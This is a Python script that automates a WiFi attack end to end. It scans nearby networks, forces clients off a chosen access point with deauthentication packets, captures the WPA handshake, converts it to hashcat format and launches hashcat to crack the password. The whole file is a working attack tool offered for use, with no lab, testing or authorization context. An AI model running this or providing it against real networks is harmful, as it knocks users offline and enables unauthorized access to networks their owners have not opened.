import os, subprocess, shutil
import time
from pathlib import Path
"""
a powerfull tool that catches wifi handshakes and uses a worldlist to crack the hash, 
- "Offline Attack"
Requires Root/Sudo.
"""

OUTPUT_DIR = Path("handshake_output")

def handshake_captured(output_dir, bssid):
    cap_files = list(output_dir.glob("capture-*.cap"))
    if not cap_files:
        return False
    latest = max(cap_files, key=lambda p: p.stat().st_mtime)
    result = subprocess.run(
        ['aircrack-ng', '-a2', '-b', bssid, str(latest)],
        text=True,
        capture_output=True
    )
    return "1 handshake" in result.stdout


def main():
    if os.geteuid() != 0:
        print("[-] You need to have root privileges to run this script.\n[-] Please try again, this time using 'sudo'.\n Exiting.")
        return
    if shutil.which("aircrack-ng") is None:
        print("[-] Aircrack-ng not found.")
        return
    if shutil.which("hcxpcapngtool") is None:
        print("[-] hcxtools not found")
        return
    print("[!] Avaliable Network Interfaces: ")
    output = subprocess.run(
        ['ip', '-br', 'link', 'show'],
        text=True,
        capture_output=True
    )
    print(output.stdout)
    while True:
        deviceInterface = input("[?] Enter Your Device Interface~$ ")
        if deviceInterface not in output.stdout:
            print("[-] Invalid Device Name.")
        else:
            print("[+] Found Device Name.")
            break
    # interface Preparing before The Attack.
    print("[+] Preparing interface for monitor mode...")
    output = subprocess.run(
        ['airmon-ng', 'check', 'kill'],
        text=True
    )
    print(output.stdout)
    output = subprocess.run(
        ['airmon-ng', 'start', deviceInterface],
        text=True,
        capture_output=True
    )
    if output.stdout.strip() :
        print(output.stdout)
    # Determine 'mon' interface.
    MON_INTERFACE = f"{deviceInterface}mon"
    output = subprocess.run(
        ['ip', 'link', 'show', MON_INTERFACE],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )
    # Device Interface Checker.
    if output.returncode != 0:
        MON_INTERFACE = deviceInterface
    
    print(f"[+] Monitor Mode Enabled on : {MON_INTERFACE}")
    print("[+] Starting network scan. Press Ctrl+C once you identify your target BSSID and Channel.")
    print("[+] Scan starting in 3 secends...")
    time.sleep(3)
    try:
        scanOutput = subprocess.Popen(
            ['airodump-ng', MON_INTERFACE],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1
        )
        for line in scanOutput.stdout:
            print(line, end=" ")
        scanOutput.wait()
    except KeyboardInterrupt:
        scanOutput.terminate()
        print("[*] Exited from Scan.")
    BSSID = input("Enter Target BSSID (MAC Address): ")
    CHANNEL = input("Enter Target Channel: ")
    CLIENT = input("Enter Target Client MAC (Optional - press Enter to deauth all): ")

    OUTPUT_DIR.mkdir(exist_ok=True)
    OUTPUT_PREFIX = f"{OUTPUT_DIR}/capture"
    print("[*] Launching packet capture in the background...")

    proc = subprocess.Popen(
        [
            "airodump-ng", "-c", str(CHANNEL),
            "--bssid", BSSID,
            "-w", OUTPUT_PREFIX,
            MON_INTERFACE,
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.STDOUT,
        text=True,
    )
    airodump_pid = proc.pid
    airodump_pid = str(airodump_pid)
    print("[*] Waiting 5 seconds for wireless card to lock onto channel")
    time.sleep(5)
    print("[+] Sending deauthentication Packets")
    if CLIENT:
        try:
            output = subprocess.Popen(
                ['aireplay-ng', '--deauth', '10', '-a', BSSID, '-c', CLIENT, '--ignore-negative-one', MON_INTERFACE],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )
            for line in output.stdout:
                print(line, end=" ")
            output.wait()
        except KeyboardInterrupt:
            output.terminate()
            print("[*] Exiting from deauthentication Packets.")
    elif not CLIENT:
        try:
            output = subprocess.Popen(
                ['aireplay-ng', '--deauth', '10', '-a', BSSID, '--ignore-negative-one', MON_INTERFACE],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )
            for line in output.stdout:
                print(line, end=" ")
            output.wait()
        except KeyboardInterrupt:
            output.terminate()
            print("[*] Exiting from deauthentication Packets.")

    print("[!] Deauth sent. the background packet capture is actively listening")
    print("Capturing.", end="", flush=True)
    elapsed = 0
    timeout = 120
    interval = 5
    while elapsed < timeout:
        if handshake_captured(OUTPUT_DIR, BSSID):   # single check, not the whole poll loop
            print("\n[+] Found Handshake.")
            break
        print(".", end="", flush=True)
        time.sleep(interval)
        elapsed += interval
    else:
        print("\n[-] No handshake found within timeout.")
    proc.terminate()
    proc.wait()
    cap_files = list(OUTPUT_DIR.glob("capture-*.cap"))
    cap_file = max(cap_files, key=lambda path: path.stat().st_mtime, default=None)
    hc_file = OUTPUT_DIR / "target_hash.hc22000"

    if cap_file is None:
        print("[-] no captrue file were found , Handshake Failed.")
        return
    else:
        print(f"[*] Newest capture file: {cap_file}")
        # Convert to a hashcat file
        print(f"[*] Converting to Hashcat mode 22000 (.hc22000)...")
        try:
            output = subprocess.Popen(
                ['hcxpcapngtool', '-o', hc_file, cap_file],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )
            for line in output.stdout:
                print(line, end=" ")
            output.wait()
        except KeyboardInterrupt:
            output.terminate()
            print("[*] Exiting from Hashing.")
        print(f"[+] Your hashcat file is saved at: {hc_file}")
        # Restoring Wifi Services.
        print(f"[+] Reverting interface out of monitor mode...")
        output = subprocess.run(
            ['airmon-ng', 'stop', MON_INTERFACE,],
            text=True,
            capture_output=True
        )
        if output.returncode != 0:
            print(f"[!] Error has Occured: {output.stderr}")
        
        print("[*] Restarting NetworkManager Services.")
        output = subprocess.run(
            ['systemctl', 'restart', 'NetworkManager'],
            text=True,
            capture_output=True
        )
        if output.returncode !=0:
            print(f"[!] Error has Occured: {output.stderr}")
        output = subprocess.run(
            ['rfkill', 'unblock', 'wifi'],
            text=True,
            capture_output=True
        )
        if output.returncode !=0:
            print(f"[!] Error has Occured: {output.stderr}")
        print("[+] Internet Services Restored.")
        # Automatic Hashcat
        choice = input("[?] Would you like to HashCat the file for the password (Y/n)~$ ")
        if not choice or 'y' in choice:
            try:
                procHashcat = subprocess.Popen(
                    ['hashcat', '-m', '22000', hc_file],
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    text=True,
                    bufsize=1
                )
                for line in procHashcat.stdout:
                    print(line, end=" ")
                procHashcat.wait()
            except KeyboardInterrupt:
                procHashcat.terminate()
                print("[!] Hashcat Stopped.")
        print("[*] Exiting.")
        return